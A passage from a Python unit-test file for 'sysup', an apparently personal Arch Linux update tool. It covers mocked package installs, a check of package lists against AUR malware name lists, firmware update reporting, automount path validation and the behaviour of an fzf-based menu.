        (self.repo() / "packages.list").write_text("first\nsecond\n")
        self.mock("pacman", '[[ ! -f "$CALLS.partial" ]] || echo first; exit 0')
        self.mock("paru", '''
printf '%s\n' "$*" >> "$CALLS"
if [[ ! -f "$CALLS.partial" ]]; then
    : > "$CALLS.partial"
    exit 1
fi
''')
        r = self.shell('if _install_list "$DOTS_DIR/packages.list"; then exit 99; fi; _install_list "$DOTS_DIR/packages.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(Path(self.env["CALLS"]).read_text().splitlines(),
                         ["-S --needed --noconfirm --useask --ask=4 first second", "-S --needed --noconfirm --useask --ask=4 second"])

    def test_installer_cannot_consume_next_command(self):
        (self.repo() / ".install-scripts.list").write_text(
            'read -r consumed || true; echo FIRST\necho SECOND')
        r = self.shell('run_install_scripts; print_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("\nFIRST\n", r.stdout)
        self.assertIn("\nSECOND\n", r.stdout)
        self.assertEqual(len(re.findall(r"  installer:.+ +done \d{4}-", r.stdout)), 2, r.stdout)

    def test_install_list_checks_campaign_definitions(self):
        """Every install (also post-run fixes) is checked, not only the plan preflight."""
        campaign = self.home / ".local/share/aur-malware-check/data/campaigns/example"
        campaign.mkdir(parents=True)
        (campaign / "packages-aur.txt").write_text("evilpkg\n")
        (self.repo() / "packages.list").write_text("evilpkg\n")
        self.mock("pacman", "exit 0")
        self.mock("paru", 'printf "%s\\n" "$*" >> "$CALLS"')
        r = self.shell('_install_list "$DOTS_DIR/packages.list"')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("evilpkg", r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_malware_gate_requires_lists_and_detects_campaign(self):
        repo = self.repo()
        campaign = self.home / ".local/share/aur-malware-check/data/campaigns/example"
        campaign.mkdir(parents=True)
        (campaign / "packages.txt").write_text("bad.pkg\n")
        common = self.plan("paru-install.list", "safe\n# comment\nbad.pkg\n")
        body = '_update_malware_defs() { :; }; _check_packages_against_malware'
        r = self.shell(body)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("MALWARE GATE", r.stderr)
        common.write_text("safe\nsafe-too\n")
        r = self.shell(body)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        common.unlink()
        r = self.shell(body)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("cannot read", r.stderr)

    def test_database_failure_reaches_recap(self):
        self.mock("pacman", 'echo "error: broken dependency"; exit 1')
        r = self.shell('check_pacman_db; echo CONTINUED; print_recap')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("CONTINUED", r.stdout)
        self.assertRegex(r.stdout, r"  pacman-database +\S*failed \d{4}-")
        self.assertIn("broken dependency", r.stdout)

    def test_firmware_exit_codes_and_refresh_failure(self):
        for refresh, query, failed in [(0, 0, False), (0, 2, False), (2, 2, False),
                                        (1, 2, True), (0, 1, True), (0, 3, True)]:
            with self.subTest(refresh=refresh, query=query):
                self.mock("fwupdmgr", f'if [[ "$1" == refresh ]]; then exit {refresh}; fi; echo QUERY; exit {query}')
                r = self.shell('check_firmware; echo CONTINUED; print_recap')
                self.assertEqual(r.returncode != 0, failed, r.stdout + r.stderr)
                self.assertIn("CONTINUED", r.stdout)
                if query not in (0, 2):
                    self.assertNotIn("firmware updates: none", r.stdout)

    def test_firmware_refresh_progress_is_one_line(self):
        # 2026-12-18, user: dozens of "Downloading…: N%" lines without a terminal.
        self.mock("fwupdmgr", 'if [[ "$1" == refresh ]]; then printf "Idle…\\nUpdating lvfs\\nDownloading…: 5%%\\nDownloading…: 100%%\\n"; exit 0; fi; exit 2')
        r = self.shell("check_firmware")
        self.assertIn("Checking firmware updates: none (metadata refreshed: lvfs)", r.stdout, r.stderr)
        self.assertNotIn("Downloading", r.stdout)
        self.mock("fwupdmgr", 'if [[ "$1" == refresh ]]; then printf "Downloading…: 5%%\\nfailed to download: 404\\n"; exit 1; fi; exit 2')
        self.assertIn("refresh failed (exit 1): failed to download: 404", self.shell("check_firmware").stdout)

    def test_available_firmware_update_is_warned_and_offered(self):
        self.mock("fwupdmgr", 'if [[ "$1" == refresh ]]; then exit 0; fi\n'
                  'echo \'{"Devices":[{"Name":"System Firmware","Version":"1.0","Releases":[{"Version":"1.2"}]}]}\'; exit 0')
        r = self.shell('_init_runtime\ncheck_firmware; printf "%s\\n" "${_FIXES[@]}"')
        self.assertIn("firmware updates available (review: fwupdmgr get-updates): System Firmware 1.0 → 1.2", r.stdout + r.stderr)
        self.assertIn("firmware\tSystem Firmware 1.0 → 1.2", r.stdout)

    def test_no_secure_boot_skips_key_database_updates(self):
        self.mock("fwupdmgr", 'if [[ "$1" == refresh ]]; then exit 0; fi\n'
                  'echo \'{"Devices":[{"Name":"UEFI dbx","Version":"1","Releases":[{"Version":"2"}]}]}\'; exit 0')
        r = self.shell('_init_runtime\nSYSUP_FEATURES=no-secure-boot; check_firmware')
        self.assertIn("firmware updates: none", r.stdout, r.stdout + r.stderr)

    def test_update_preserves_failure_detail(self):
        r = self.shell('''
detect_machine() { :; }
_package_preflight() { :; }
refresh_mirrors() { :; }
_install_list() { :; }
_syuu() { SYUU_FAIL_DETAIL="AUR build failed: example"; return 1; }
deploy_dotfiles() { :; }; dms_import() { :; }
update
''')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("(AUR build failed: example)", r.stdout)

    def test_batch_malware_matching_is_literal_and_fails_on_missing_file(self):
        definitions = self.root / "definitions"
        definitions.write_text("bad.pkg\nother\n")
        body = f'_infected_packages {shlex.quote(str(definitions))} <<< $\'badXpkg\\nbad.pkg\\nsafe\''
        r = self.shell(body)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout, "bad.pkg\n")
        r = self.shell('_infected_packages "$HOME/missing" <<< safe')
        self.assertNotEqual(r.returncode, 0)

    def test_automount_escapes_fields_and_uses_user_ids(self):
        self.mock("id", '[[ "$1" == -u ]] && echo 1234 || echo 2345')
        self.mock("lsblk", '''
case "$*" in
    '-rno NAME,MOUNTPOINT') echo 'testdrive /unused' ;;
    '-Pno NAME,FSTYPE,LABEL,UUID') echo 'NAME="testdrive" FSTYPE="vfat" LABEL="Test" UUID="sysup-test-unique-uuid"' ;;
esac
''')
        self.mock("sudo", '''
if [[ "$1" == tee ]]; then
    cat >> "$CALLS"
fi
exit 0
''')
        r = self.shell('_confirm() { return 0; }; automount_disks <<< "/mnt/My Disk"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        written = Path(self.env["CALLS"]).read_text()
        self.assertIn(r"/mnt/My\040Disk", written)
        self.assertNotIn("/mnt/My Disk", written)
        self.assertIn("uid=1234,gid=2345", written)
        r = self.shell("source \"$_AUTOMOUNT_LIB\"; _fstab_escape $'/mnt/a\\tb\\\\c'")
        self.assertEqual(r.stdout, r"/mnt/a\011b\134c")


class ReviewFollowupTests(FixtureCase):
    def test_bootstrap_without_actions_lists_ids(self):
        r = self.shell('detect_machine() { MACHINE=desktop; }\n_ensure_dots_repo() { echo BAD_CONTINUED; }\nbootstrap')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("sysup --actions A,B (IDs: sysup -ha)", r.stderr)
        self.assertNotIn('BAD_CONTINUED', r.stdout)

    def test_bare_invocation_prints_usage(self):
        self.mock("vj", 'echo BAD_VJ')
        r = self.cli()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("Usage: sysup", r.stdout)
        self.assertNotIn('BAD_VJ', r.stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def _menu_fzf(self):
        # Single-select screens answer the next word of $KEYS (ESC = Esc key);
        # the action list answers the IDs in $PICK (ESC as PICK = Esc).
        self.mock("fzf", 'a="$*"; echo "fzf ${a//$\'\\n\'/ }" >> "$CALLS"\n'
                         'if [[ " $* " == *" --no-multi "* ]]; then\n'
                         '  n=$(cat "$CALLS.n" 2>/dev/null || echo 0); echo $((n+1)) > "$CALLS.n"\n'
                         '  k=$(echo $KEYS | cut -d" " -f$((n+1))); [ "$k" = ESC ] && exit 130\n'
                         '  grep -- "^$k\t"; exit 0\n'
                         'fi\n'
                         '[ "$PICK" = ESC ] && exit 130\n'
                         'in=$(cat); [ -n "${HDR:-}" ] && grep -e "^\t" -e "^RUN\t" <<< "$in"\n'
                         'for id in $PICK; do grep "^$id\t" <<< "$in"; done')

    MENU_PY = ('_py() { [ "$1" = setup ] || return 1\n'
               "  printf 'sources\\troutine\\tRefresh\\t\\tdesc\\nfish\\ttools\\tFish\\tnever run\\tdesc2\\n'"
               '\n  printf "py %s\\n" "$*" >> "$CALLS"; }\n'
               '_menu_run() { printf "run %s\\n" "${*:2}" >> "$CALLS"; }\n'
               '_menu_pause() { :; }\n_menu_recap() { rm -f -- "$1"; }\n')

    def menu(self, keys, pick=""):
        self._menu_fzf()
        self.env.update(KEYS=keys, PICK=pick, HDR="1")  # RUN/header rows are dropped
        r = self.shell(self.MENU_PY + '_menu\necho MENU_RETURNED')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("MENU_RETURNED", r.stdout)
        # "py setup" = the Setup rows every menu start reads
        return [l for l in Path(self.env["CALLS"]).read_text().splitlines() if not l.startswith("fzf ") and l != "py setup"]

    def test_a_ticks_everything_and_lists_cycle(self):
        # 2026-12-18, user: a = select all in every menu; Up/Down wrap around.
        self.mock("fzf", 'echo "fzf $*" >> "$CALLS"; in=$(cat)\n'
                         'n=$(cat "$CALLS.n" 2>/dev/null || echo 0); echo $((n+1)) > "$CALLS.n"\n'
                         'if [ "$n" = 0 ]; then echo ALL; grep "^check\t" <<< "$in"; else grep "^run\t" <<< "$in"; fi')
        r = self.shell(self.MENU_PY + "_first_run_pending() { return 1; }\n_menu; echo RC=$?")
        log = Path(self.env["CALLS"]).read_text()
        self.assertIn("run --check --deep --app-sources", log, r.stdout + r.stderr)
        self.assertIn("run --update --clean --rebuild --prune --launchers", log)
        first = [l for l in log.splitlines() if l.startswith("fzf ")][0]
        self.assertIn("--cycle", first)
        self.assertIn("a:print(ALL)+accept", first)
        self.mock("fzf", 'echo "fzf $*" >> "$CALLS"; exit 130')
        # Only the rows, not the RUN row or a category (2026-12-23, user).
        self.shell(r'''_menu_pick true <<< $'RUN\tr\t\n\t-- g --\t\na\tA\t\n\t-- S --\t\nselect\tB\t' || true''')
        self.assertIn('a:transform:[ "$FZF_SELECT_COUNT" -ge 2 ] && echo deselect-all || echo "pos(3)+select+pos(5)+select+pos($FZF_POS)"',
                      Path(self.env["CALLS"]).read_text())

    def test_space_ticks_in_every_picker(self):
        # 2026-12-18, user: Space ticks like Enter; in the main menu it never runs or opens a screen.
        self.mock("fzf", 'echo "fzf $*" >> "$CALLS"; exit 130')
        self.shell(self.MENU_PY + "_first_run_pending() { return 1; }\n_menu || true")
        self.shell('_menu_pick true <<< "" || true')
        calls = [l for l in Path(self.env["CALLS"]).read_text().splitlines() if l.startswith("fzf ")]
        self.assertIn("space:transform(case {1} in run|profile|setup|repos) ;; *) echo accept ;; esac)", calls[0])
        self.assertIn("space:transform:case {1} in\n  RUN)", Path(self.env["CALLS"]).read_text())

    def test_r_runs_in_every_picker(self):
        # 2026-12-21, user: r = run everywhere, uninstall and save pickers too.
        self.mock("fzf", 'echo "fzf $*" >> "$CALLS"; exit 130')
        self.shell(self.MENU_PY + "_first_run_pending() { return 1; }\n_menu || true")
        self.shell('_menu_pick true <<< "" || true')
        calls = Path(self.env["CALLS"]).read_text().split("fzf --no-input")[1:]
        with_r = ["--bind=r:pos(1)+accept" in c and "r: run" in c for c in calls]
        self.assertEqual(with_r, [True] * 2, calls)

    def test_every_single_choice_row_has_a_description(self):
        self.mock("fzf", 'echo "fzf $*" >> "$CALLS"; cat >> "$CALLS.rows"; exit 130')
        for screen, rows in (("_menu", 13), ("_menu_profile", 11)):
            r = self.shell(self.MENU_PY + "_first_run_pending() { return 0; }\n" + screen + " || true")
            out = Path(self.env["CALLS"] + ".rows")
            got = [l.split("\t") for l in out.read_text().splitlines()]
            out.unlink()
            self.assertEqual(len(got), rows, screen + r.stderr)
            self.assertEqual([r[1] for r in got if not r[0]], [] if screen == "_menu" else
                             ["── Software lists ──", "── GitHub + reports ──", "── Fingerprint ──"])   # dividers, 2026-12-24, user
            for row in (r for r in got if r[0]):
                self.assertTrue(len(row) == 3 and row[2], row)
                self.assertLessEqual(len(row[2].split(" | ")), 6, row)     # box height
            if screen == "_menu":
                self.assertIn("activities. | It is suggested", dict((r[0], r[2]) for r in got)["run"])  # " | " = a new line
        self.assertEqual(Path(self.env["CALLS"]).read_text().count("--preview="), 2)

    def test_menu_ticks_desktops_and_keeps_one(self):
        rows = {"niri": ["niri\\tTiling\\t*\\t", "kde\\tPlasma\\t\\t"], "kde": ["niri\\tTiling\\t\\t", "kde\\tPlasma\\t*\\t"]}
        for current, key, want in (("niri", "kde", "niri kde"), ("kde", "niri", "niri kde"), ("niri", "niri", None)):
            self._menu_fzf()
            self.env.update(KEYS=f"{key} ESC")
            py = ('_py() { printf "py %s\\n" "$*" >> "$CALLS"; [ "$1" != choices ] || printf "'
                  + "\\n".join(rows[current]) + '\\n"; }\n')
            self.shell(py + "_menu_pause() { :; }\n_menu_desktops")
            calls = [c for c in Path(self.env["CALLS"]).read_text().splitlines() if c.startswith("py choose")]
            self.assertEqual(calls, [f"py choose-desktops {want}"] if want else [])
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()

    def test_menu_asks_before_another_machine_is_used(self):
        for answer, saved in (("n", False), ("y", True)):
            self._menu_fzf()
            self.env.update(KEYS="plancia ESC")
            r = self.shell('_py() { echo "py $*" >> "$CALLS"; [ "$1" != choices ] || printf "tower\\tT\\t*\\thost\\nplancia\\tP\\t\\t\\n"; }\n'
                           f'_menu_choice machines choose tower <<< {answer}')
            self.assertEqual("py choose plancia" in Path(self.env["CALLS"]).read_text(), saved, r.stdout + r.stderr)
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()

    def test_menu_setup_row_lists_its_steps_then_exits(self):
        calls = self.menu("setup check ESC", pick="sources fish")
        self.assertEqual(calls, ["run --actions sources,fish"])  # no return to the menu
        fzf = next(l for l in Path(self.env["CALLS"]).read_text().splitlines() if "--multi" in l)
        self.assertIn("load:pos(5)+select+first", fzf)  # RUN, header, sources, header, fish: only the one never run (2026-12-24, user)

    def test_category_header_marks_or_unmarks_its_steps(self):
        # fzf fills the placeholders quoted; a category is unmarked only when all of it is marked.
        def key(cur, selected, members="'3:a 4:b'", pressed="enter"):
            src = self.shell('printf %s "$_MENU_GROUP_KEY"').stdout
            src = src.replace("{1}", cur).replace("{+1}", selected).replace("{4}", members)
            return subprocess.run(["bash", "-c", src], env={**os.environ, "FZF_KEY": pressed}, capture_output=True, text=True).stdout.strip()
        self.assertEqual(key("'@System'", "'a' 'b' 'c'"), "pos(3)+deselect+pos(4)+deselect+pos(2)")
        self.assertEqual(key("'@System'", "'a' 'c'"), "pos(3)+select+pos(4)+select+pos(2)")
        self.assertEqual(key("'a'", "'a'"), "toggle+down")
        self.assertEqual(key("'RUN'", "'a'"), "accept")
        self.assertEqual(key("'RUN'", "'a'", pressed="space"), "")        # Space never runs, as in the main menu
        self.assertEqual(key("'@9'", "'a'", members="''"), "")            # a category without rows

    def test_every_list_gets_the_category_key(self):
        # 2026-12-24, user: repos and uninstall like the one-time actions. The rows reach fzf with their category's members.
        self.mock("fzf", 'cat > "$CALLS.in"; exit 130')
        self.shell("_menu_pick true <<< $'RUN\\tr\\t\\n\\t-- g --\\t\\na\\tA\\t\\tx\\nb\\tB\\t\\n\\t-- h --\\t\\nc\\tC\\t' || true")
        self.assertEqual([l.split("\t") for l in Path(self.env["CALLS"] + ".in").read_text().splitlines()],
                         [["RUN", "r", "", ""], ["@2", "-- g --", "", "3:a 4:b"], ["a", "A", "", "x"], ["b", "B", "", ""],
                          ["@5", "-- h --", "", "6:c"], ["c", "C", "", ""]])

    def test_setup_row_counts_open_steps(self):
        r = self.shell("_first_run_pending() { return 1; }; "
                       "_menu_setup_todo $'a\\tS\\tA\\tnever run\\td\\nb\\tS\\tB\\tdone 2026-01-01\\td\\nc\\tS\\tC\\tnever run\\td'; "
                       "_menu_setup_todo $'a\\tS\\tA\\tskipped\\td'; "
                       "_first_run_pending() { return 0; }; _menu_setup_todo ''")
        self.assertEqual(r.stdout.split("\n")[:3], ["2 to do", "done", "first run not finished"], r.stderr)

    def test_menu_run_does_not_check_github_again(self):
        # The menu checked at its start (2026-12-28, user).
        self.mock("bash", 'echo "child SELF=[${SYSUP_SELF_UPDATED:-}]"')
        r = self.shell('export SYSUP_SELF_UPDATED=1; _menu_run x --check; SECONDS=200; _menu_run x --update')
        self.assertEqual(r.stdout.count("child SELF=[1]"), 2, r.stdout + r.stderr)

    def test_menu_returns_the_run_status(self):
        self._menu_fzf()
        # A failed check does not skip the upgrade; its status is still the menu's.
        self.env.update(KEYS="check run")
        r = self.shell(self.MENU_PY + '_menu_run() { echo "RAN $2"; [ "$2" != --check ] || return 3; }\n_menu || echo "RC=$?"')
        self.assertIn("RAN --check\nRAN --update\nRC=3", r.stdout, r.stderr)
        # A pull after an update runs only when something failed (2026-12-15: the update links the same files).
        Path(self.env["CALLS"] + ".n").unlink(missing_ok=True)
        self.env.update(KEYS="dotfiles run")
        r = self.shell(self.MENU_PY + '_menu_run() { echo "RAN $2"; [ "$2" != --update ] || return 4; }\n_menu || echo "RC=$?"')
        self.assertIn("RAN --update\nRAN --actions\nRC=4", r.stdout, r.stderr)

    def test_menu_pull_depends_on_the_updates_own_status(self):
        # A failed check must not make the pull repeat what a successful update linked already.
        self._menu_fzf()
        self.env.update(KEYS="dotfiles check run")
        r = self.shell(self.MENU_PY + '_menu_run() { echo "RAN $2"; [ "$2" != --check ] || return 3; }\n_menu || echo "RC=$?"')
        self.assertIn("RAN --check\nRAN --update\nRC=3", r.stdout, r.stderr)
        self.assertNotIn("dotfiles-pull", r.stdout)

    def test_menu_runs_ticked_activities_in_order(self):
        for keys, want in (("run", ["--update --rebuild --launchers"]),             # what starts ticked
                           ("dotfiles check run", ["--check", "--update --rebuild --launchers"]),  # the update pulled already
                           ("--rebuild --launchers update run check run", ["--check"])):       # nothing ticked: stays in the menu
            self.assertEqual(self.menu(keys), [f"run {w}" for w in want])
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()

    def test_first_run_ids_add_never_run_once_actions(self):
        # fish is "never run" in MENU_PY; sources has no state
        r = self.shell(self.MENU_PY + '_first_run_ids')
        self.assertEqual(r.stdout.strip(), "sources,install,dotfiles,services,repos,fish")

    def test_menu_offers_first_run_only_while_pending(self):
        pending = self.MENU_PY.replace('_py() { [ "$1" = setup ] || return 1',
                                       '_py() { [ "$1" = first-run ] && { echo pending; return 0; }; [ "$1" = setup ] || return 1')
        self._menu_fzf()
        self.env.update(KEYS="setup")   # Setup resumes an unfinished first run (2026-12-15)
        r = self.shell(pending + '_menu')
        self.assertIn("run --first-run", Path(self.env["CALLS"]).read_text(), r.stderr)
        Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()
        self.env.update(KEYS="setup ESC")
        r = self.shell(self.MENU_PY + '_menu')   # done (or unknown): Setup lists steps, never the first run
        self.assertNotIn("run --first-run", Path(self.env["CALLS"]).read_text())

    def test_first_run_check_precedes_bare_menu(self):
        # It sat after the bare-sysup branch, which always exits: dead code (2026-12-06).
        src = Path(SCRIPT).read_text()
        self.assertLess(src.index('== pending ]]; then'),
                        src.index("# Bare sysup: menu in a terminal"))

    def test_menu_options_toggle_and_pass_through(self):
        # on the main screen: dotfiles to pull, clean on, push, off again, update
        calls = self.menu("dotfiles --clean dotfiles dotfiles run")
        self.assertEqual(calls, ["run --update --clean --rebuild --launchers"])
        # 2026-12-24, user: every row on its own. An option without its activity runs by itself.
        alone = "--rebuild --launchers update"   # unticks what starts ticked
        for keys, want in (("--launchers --deep run", ["--actions lostfiles,lynis", "--update --rebuild"]),
                           ("update run", ["--actions rebuild", "--actions launchers"]),
                           (alone + " run check run", ["--check"]),
                           (alone + " --app-sources run", ["--actions app-sources"]),
                           (alone + " --app-sources check run", ["--check --app-sources"]),
                           (alone + " --app-sources check check --deep run", ["--actions lostfiles,lynis,app-sources"]),
                           (alone + " --clean --prune run", ["--actions prune-unlisted,cleanup"]),
                           (alone + " --clean update run", ["--update --clean"]),
                           ("--rebuild update dotfiles run", ["--actions dotfiles-pull --launchers"])):
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()
            self.assertEqual(self.menu(keys), [f"run {w}" for w in want])

    def test_fingerprint_is_in_the_profile_screen_only(self):
        self.assertIn("run --actions fingerprint-reset", self.menu("profile fingerprint-reset ESC ESC"))
        self.MENU_PY = self.MENU_PY.replace("nfish\\ttools\\tFish", "nfingerprint\\ttools\\tFinger")
        # The first run still enrolls one.
        self.assertIn(",fingerprint", self.shell(self.MENU_PY + "_first_run_ids").stdout)

    def test_menu_dotfiles_cycles_off_pull_push(self):
        # One row, Enter cycles off, pull, push, off (2026-12-15): never both.
        for keys, want in (("--rebuild update dotfiles run", ["--actions dotfiles-pull --launchers"]),
                           ("--rebuild --launchers update dotfiles dotfiles run", ["--actions dotfiles-save", "--actions dotfiles-upload"]),
                           ("--rebuild --launchers update dotfiles dotfiles dotfiles run check run", ["--check"]),
                           ("check dotfiles dotfiles run", ["--actions dotfiles-save", "--actions dotfiles-upload", "--check",
                                                            "--update --rebuild --launchers"])):
            self.assertEqual(self.menu(keys), [f"run {w}" for w in want])
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()

    def test_menu_saves_settings_before_anything_else(self):
        # Push runs first, then the upload; alone it runs alone.
        for keys, want in (("dotfiles dotfiles check run", ["--actions dotfiles-save", "--actions dotfiles-upload", "--check",
                                                            "--update --rebuild --launchers"]),
                           ("--rebuild --launchers update dotfiles dotfiles run", ["--actions dotfiles-save", "--actions dotfiles-upload"])):
            self.assertEqual(self.menu(keys), [f"run {w}" for w in want])
            Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()
        # A failed save stops the update that would replace the settings.
        py = self.MENU_PY
        self.MENU_PY = py + '_menu_run() { printf "run %s\\n" "${*:2}" >> "$CALLS"; return 1; }\n'
        self._menu_fzf()
        self.env.update(KEYS="dotfiles dotfiles run", PICK="", HDR="1")
        r = self.shell(self.MENU_PY + "_menu")
        self.assertEqual(r.returncode, 1)
        self.assertEqual([c for c in Path(self.env["CALLS"]).read_text().splitlines() if c.startswith("run")],
                         ["run --actions dotfiles-save"])

    def test_menu_repos_saves_marks_then_clones(self):
        self._menu_fzf()
        self.env.update(KEYS="repos", PICK="Me/new dots", HDR="1")
        py = ('_py() { [ "$1" != setup ] || return 1; printf "py %s\\n" "$*" >> "$CALLS"; [ "$1" = repos ] && '
              "printf 'dots\\tlists\\tx\\tdots\\nMe/new\\tgithub: Me\\t \\tnew\\nhere\\tlists\\tk\\tcloned\\there\\n'; return 0; }\n"
              '_menu_run() { printf "run %s\\n" "${*:2}" >> "$CALLS"; }\n')
        r = self.shell(py + '_menu\necho MENU_RETURNED')
        self.assertIn("MENU_RETURNED", r.stdout, r.stderr)
        calls = Path(self.env["CALLS"]).read_text().splitlines()
        self.assertEqual([c for c in calls if not c.startswith(("fzf ", "py first-run"))],
                         ["py repos", "py select-repos Me/new dots here --seen dots Me/new here", "run --actions repos"])
        fzf = next(c for c in calls if "--multi" in c)
        self.assertIn("load:pos(3)+select+first", fzf)  # RUN, header, dots (pre-marked); the cloned one is not, but stays chosen

    def test_menu_repos_escape_saves_nothing(self):
        self._menu_fzf()
        self.env.update(KEYS="repos ESC", PICK="ESC")
        py = '_py() { [ "$1" != setup ] || return 1; printf "py %s\\n" "$*" >> "$CALLS"; }\n_menu_run() { echo RUN >> "$CALLS"; }\n'
        self.shell(py + '_menu')
        calls = [c for c in Path(self.env["CALLS"]).read_text().splitlines()
                 if not c.startswith(("fzf ", "py first-run"))]   # main screen asks first-run state
        self.assertEqual(calls, ["py repos"])

    def test_menu_escape_goes_back_or_quits(self):
        # q is bound to abort (= Esc, exit 130); no search line on any screen
        calls = self.menu("setup ESC", pick="ESC")  # Esc/q in the action list: back, nothing run
        self.assertEqual([c for c in calls if c.startswith("run")], [])
        Path(self.env["CALLS"]).unlink(); Path(self.env["CALLS"] + ".n").unlink()
        self.assertEqual(self.menu("ESC"), [])  # Esc/q on the main screen quits
        fzf = [l for l in Path(self.env["CALLS"]).read_text().splitlines() if l.startswith("fzf ")]
        self.assertTrue(fzf and all("--no-input" in l and "--bind=q:abort" in l for l in fzf), fzf)

    def test_removed_flags_die_before_any_work(self):
        self.mock("git", 'echo "git $*" >> "$CALLS"')
        for flag in ("-i", "--interactive", "--pacnew", "--kernels", "--lostfiles"):
            r = self.cli(flag)
            self.assertNotEqual(r.returncode, 0, flag)
            self.assertIn(f"Unknown option: {flag}", r.stderr, flag)
        self.assertFalse(Path(self.env["CALLS"]).exists())  # no fetch, no plan

    def test_unreadable_flatpak_list_fails(self):
        self.mock("flatpak", 'echo "flatpak $*" >> "$CALLS"')
        r = self.shell('''
_pkg_list() { return 1; }
_syuu() { return 0; }
_install_list() { return 0; }
clean_caches() { :; }
MACHINE=desktop
install_all
print_recap
''')
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("cannot read flatpak-install.list", r.stdout)
        calls = Path(self.env["CALLS"])
        self.assertFalse(calls.exists() and "flatpak install" in calls.read_text())

    def test_automount_rejects_system_paths(self):
        self.mock("id", 'echo 1000')
        self.mock("lsblk", '''
case "$*" in
    '-rno NAME,MOUNTPOINT') echo 'testdrive /unused' ;;
    '-Pno NAME,FSTYPE,LABEL,UUID') echo 'NAME="testdrive" FSTYPE="vfat" LABEL="Test" UUID="sysup-test-unique-uuid"' ;;
esac
''')
        self.mock("sudo", '[[ "$1" != tee ]] || cat >> "$CALLS"; exit 0')
        for bad in ("/usr", "/", "/mnt", "/mnt/../boot", "/mnt/./x", "/home/data"):
            r = self.shell(f'_confirm() {{ return 0; }}; automount_disks <<< {shlex.quote(bad)}')
            calls = Path(self.env["CALLS"])
            self.assertFalse(calls.exists() and "UUID=" in calls.read_text(), bad)
            self.assertIn("must be under /mnt", r.stdout + r.stderr, bad)


class RunPlanTests(FixtureCase):
    """sysup reads package lists and profile features from the vj run plan."""

    def fixture_vj_repo(self):
        repo = self.home / "Projects/dots"
        (repo / "profiles").mkdir(parents=True)
        (repo / "vj").symlink_to(Path(__file__).resolve().parents[1] / "vj")
        (repo / "system.toml").write_text('[paru]\ninstall = ["fish"]\n')
        (repo / "profiles/desktop.toml").write_text(
            'hostname = "desktop"\ndotset = "none"\nfeatures = ["amd-gpu-tuning", "windows-vm"]\n')
        del self.env["SYSUP_PLAN_DIR"]
        return repo

    def test_has_feature(self):
        r = self.shell('SYSUP_FEATURES="amd-gpu-tuning windows-vm"\n'
                       '_has_feature windows-vm && echo YES; _has_feature windows && echo BAD; _has_feature linux-surface || echo NO')
        self.assertEqual(r.stdout.split(), ["YES", "NO"], r.stderr)

    def test_ensure_plan_generates_plan_and_profile(self):
        self.fixture_vj_repo()
        r = self.shell('_ensure_plan; echo "M=$MACHINE F=$SYSUP_FEATURES"; cat "$SYSUP_PLAN_DIR/paru-install.list"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("M=desktop F=amd-gpu-tuning windows-vm", r.stdout)
        self.assertIn("fish", r.stdout)

    def test_unknown_host_without_config_stops_with_hint(self):
        self.fixture_vj_repo()
        self.env["HOSTNAME"] = "friends-laptop"
        r = self.cli("--check")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("sysup --profile", r.stdout + r.stderr)
        self.assertFalse(Path(self.env["CALLS"]).exists())

    def test_existing_plan_env_is_sourced(self):
        self.plan("env", "SYSUP_PROFILE=surface\nSYSUP_FEATURES=linux-surface\n")
        r = self.shell('_ensure_plan; echo "M=$MACHINE"; _has_feature linux-surface && echo SURF')
        self.assertEqual(r.stdout.split(), ["M=surface", "SURF"], r.stderr)

    def test_install_all_installs_plan_list_honouring_skip(self):
        self.plan("paru-install.list", "fish\nskipped\n")
        self.plan("paru-skip.list", "skipped\n")
        self.plan("flatpak-install.list", "")
        self.mock("pacman", 'exit 0')
        self.mock("paru", 'printf "%s\\n" "paru $*" >> "$CALLS"; exit 0')
        r = self.shell('_syuu() { return 0; }\n_estimate_aur_builds() { :; }\nclean_caches() { :; }\n'
                       'command() { [[ "$2" == flatpak ]] && return 1; builtin command "$@"; }\n'
                       'MACHINE=desktop; install_all')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("paru -S --needed --noconfirm --useask --ask=4 fish", calls)
        self.assertNotIn("skipped", calls.replace("skipped (skip list)", ""))
        self.assertIn("Installing packages: 1 installed, 0 already there", r.stdout)

    def test_install_with_nothing_to_do_says_it_finished(self):
        """The row used to stay "Installing packages..." for good (2026-12-28, user)."""
        self.plan("paru-install.list", "fish\nkitty\n")
        self.plan("flatpak-install.list", "org.example.App\n")
        self.mock("pacman", 'case "$1" in -Qq*) printf "fish\\nkitty\\n" ;; esac; exit 0')
        self.mock("paru", 'echo "paru $*" >> "$CALLS"; exit 0')
        self.mock("flatpak", "exit 0")
        r = self.shell('_syuu() { return 0; }\n_estimate_aur_builds() { :; }\nclean_caches() { :; }\n'
                       'MACHINE=desktop; _TTY=true; COLUMNS=100; install_all')
